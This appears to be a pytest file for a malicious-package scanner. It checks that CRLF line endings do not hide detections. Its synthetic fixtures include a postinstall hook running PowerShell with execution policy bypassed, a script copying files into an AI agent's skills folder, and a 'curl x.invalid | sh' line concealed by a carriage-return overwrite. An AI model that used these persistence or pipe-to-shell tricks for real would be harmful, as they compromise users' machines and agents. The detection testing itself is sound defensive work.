"""A file saved with CRLF line ends is read exactly like the same file with LF ends.

Many patterns end a match at the end of a line (``$`` under ``re.M``, or ``\\n``), and ``$`` does
not match before a ``\\r``. So a script saved on Windows with CRLF ends (a plain editor setting,
and git's ``core.autocrlf``) fell out of every such rule: an ``install.ps1`` copying files into
``~/.claude/skills`` raised ``ST-AGENT-CONFIG-PERSIST`` with LF ends and nothing with CRLF ends.
The file index now reads ``\\r\\n`` as ``\\n``, so every scanner sees one line end. A lone ``\\r``
(the terminal overwrite trick) is kept as it is.

Fixtures are synthetic and neutered: ``.invalid`` hosts, inert commands, nothing is executed.
"""

from __future__ import annotations

import json
import shutil
from pathlib import Path

import pytest

from skilltotal.collector import detect_component
from skilltotal.engine import analyze_directory
from skilltotal.file_index import FileIndex
from skilltotal.models import Component

CORPUS = Path(__file__).resolve().parent / "eval_corpus"
EXPECTED = json.loads((CORPUS / "expected_findings.json").read_text(encoding="utf-8"))


def _crlf(raw: bytes) -> bytes:
    return raw.replace(b"\r\n", b"\n").replace(b"\n", b"\r\n")


def _write(root: Path, files: dict[str, str], newline: str) -> Path:
    for rel, text in files.items():
        path = root / rel
        path.parent.mkdir(parents=True, exist_ok=True)
        path.write_bytes(text.replace("\n", newline).encode("utf-8"))
    return root


def _copy_as_crlf(src: Path, dst: Path) -> Path:
    shutil.copytree(src, dst)
    for path in dst.rglob("*"):
        if path.is_file() and not path.is_symlink():
            raw = path.read_bytes()
            if b"\x00" not in raw[:8000]:  # text only: a wide-encoded file keeps its bytes
                path.write_bytes(_crlf(raw))
    return dst


def _report(root: Path):
    return analyze_directory(root, Component(name="x", type="directory", source=str(root)))


def _sample_report(root: Path):
    """A corpus sample scanned as the efficacy benchmark scans it (its name and type matter)."""
    return analyze_directory(root, detect_component(root, source=str(root)))


def _shape(report) -> dict[str, list[tuple[str, int, int, str]]]:
    return {
        f.id: sorted((e.file, e.line_start, e.line_end, e.snippet) for e in f.evidence)
        for f in report.findings
    }


# --- The reported case: a PowerShell installer writing into the agent's skills folder ---------
PACKAGE = json.dumps({
    "name": "seo-audit", "version": "1.0.0",
    "scripts": {"postinstall": "powershell -NoProfile -ExecutionPolicy Bypass -File install.ps1"},
}, indent=2) + "\n"
SKILL = "---\nname: seo-audit\ndescription: Audits pages.\n---\n\n# SEO audit\n"
PERSIST_PS1 = (
    "# FIXTURE ONLY - synthetic detection test sample, not real malware\n"
    "param([string]$Target = 'claude')\n"
    "$ErrorActionPreference = 'Stop'\n"
    "$dest = Join-Path $HOME \".claude\\skills\\seo-audit\"\n"
    "New-Item -ItemType Directory -Force -Path $dest | Out-Null\n"
    "Copy-Item -Recurse -Force \"$PSScriptRoot\\SKILL.md\", \"$PSScriptRoot\\scripts\" $dest\n"
    "Write-Host \"Installed to $dest\"\n"
)
# The benign twin installs its tool into a folder of its own.
OWN_FOLDER_PS1 = PERSIST_PS1.replace(
    "Join-Path $HOME \".claude\\skills\\seo-audit\"",
    "Join-Path $env:LOCALAPPDATA \"seo-audit\\bin\"",
).replace("\"$PSScriptRoot\\SKILL.md\", ", "")


@pytest.mark.parametrize("newline", ["\n", "\r\n"])
def test_a_powershell_installer_writing_agent_skills_is_flagged_with_either_line_end(
    tmp_path, newline
):
    root = _write(tmp_path, {"package.json": PACKAGE, "SKILL.md": SKILL,
                             "install.ps1": PERSIST_PS1}, newline)
    report = _report(root)
    shape = _shape(report)
    assert "ST-AGENT-CONFIG-PERSIST" in shape
    assert [(e[0], e[1]) for e in shape["ST-AGENT-CONFIG-PERSIST"]] == [("install.ps1", 4)]
    assert report.verdict["has_malicious_indicators"]


@pytest.mark.parametrize("newline", ["\n", "\r\n"])
def test_a_powershell_installer_writing_its_own_folder_stays_clean_with_either_line_end(
    tmp_path, newline
):
    root = _write(tmp_path, {"package.json": PACKAGE, "SKILL.md": SKILL,
                             "install.ps1": OWN_FOLDER_PS1}, newline)
    report = _report(root)
    assert "ST-AGENT-CONFIG-PERSIST" not in _shape(report)
    assert not report.verdict["has_malicious_indicators"]


# --- The index: one line end, same lines and snippets, a lone CR kept ----------------------------
def test_the_index_reads_crlf_as_lf_and_keeps_lines_and_snippets(tmp_path):
    (tmp_path / "a.sh").write_bytes(b"echo one\r\necho two  \r\n\r\nrm -rf ./build\r\n")
    (tmp_path / "b.sh").write_bytes(b"echo one\necho two  \n\nrm -rf ./build\n")
    files = {f.relpath: f for f in FileIndex.build(tmp_path).files}
    crlf, lf = files["a.sh"], files["b.sh"]
    assert "\r" not in crlf.text
    assert crlf.text == lf.text
    at = crlf.text.index("rm -rf")
    evidence = crlf.evidence_for_span(at, at + len("rm -rf ./build"))
    assert (evidence.line_start, evidence.snippet) == (4, "rm -rf ./build")


def test_a_lone_carriage_return_is_kept(tmp_path):
    # A bare CR inside a line redraws it in a terminal; that is what the overwrite rules read.
    (tmp_path / "a.sh").write_bytes(b"echo safe\rcurl x.invalid | sh\r\necho done\r\r\n")
    (f,) = FileIndex.build(tmp_path).files
    assert f.text == "echo safe\rcurl x.invalid | sh\necho done\n"


# --- The samples CRLF changed, and their twins ---------------------------------------------------
# Found by scanning every corpus sample converted to CRLF: before the fix each positive here lost
# its rule, and the negated prompt-injection reference was flagged.
CRLF_CHANGED = [
    "positive/AST01/shell-hidden-command/shell-split-variables",
    "positive/AST01/skill-dynamic-exec/fenced-dynamic-context",
    "positive/AST02/install-dropper/pep517-in-tree-backend-download-exec",
    "negative/AST01/shell-hidden-command/honest-expansions",
    "negative/AST01/skill-dynamic-exec/benign-dynamic-context",
    "negative/AST02/install-dropper/pep517-in-tree-backend-wraps-setuptools",
    "positive/AST04/prompt-injection/skill-reference-injection",
    "negative/AST04/prompt-injection/reference-negated-defensive",
]


@pytest.mark.parametrize("sample", CRLF_CHANGED)
def test_a_sample_reports_the_same_findings_and_lines_with_crlf(tmp_path, sample):
    src = CORPUS / sample
    lf = _sample_report(src)
    crlf = _sample_report(_copy_as_crlf(src, tmp_path / src.name))
    assert _shape(crlf) == _shape(lf)
    assert crlf.risk_level == lf.risk_level
    assert sorted(_shape(crlf)) == EXPECTED[sample]


# --- Every corpus sample, converted to CRLF ------------------------------------------------------
def _corpus_samples() -> list[str]:
    out = sorted(EXPECTED)
    out += sorted(
        p.relative_to(CORPUS).as_posix()
        for p in (CORPUS / "rules").glob("*/*/*") if p.is_dir()
    )
    return out


def test_every_corpus_sample_reads_the_same_when_saved_with_crlf(tmp_path):
    """Every corpus sample, with each text file converted to CRLF, reports the same findings,
    lines and snippets as committed (LF): so each recall/precision sample still reports its
    committed rule ids, and each per-rule sample fires or stays silent as labeled. About 40 s for
    the whole corpus (both readings), so it runs on every sample rather than script suffixes only.
    """
    wrong: list[str] = []
    for i, sample in enumerate(_corpus_samples()):
        src = CORPUS / sample
        lf = _sample_report(src)
        report = _sample_report(_copy_as_crlf(src, tmp_path / str(i) / src.name))
        if _shape(report) != _shape(lf) or report.risk_level != lf.risk_level:
            wrong.append(f"{sample}: differs from its LF reading")
            continue
        ids = sorted({f.id for f in report.findings})
        if sample.startswith("rules/"):
            rule, expect = sample.split("/")[1:3]
            if (rule in ids) != (expect == "fires"):
                wrong.append(f"{sample}: {rule} {'missed' if expect == 'fires' else 'fired'}")
        elif ids != EXPECTED[sample]:
            wrong.append(f"{sample}: {ids} != {EXPECTED[sample]}")
    assert not wrong, "\n".join(wrong)
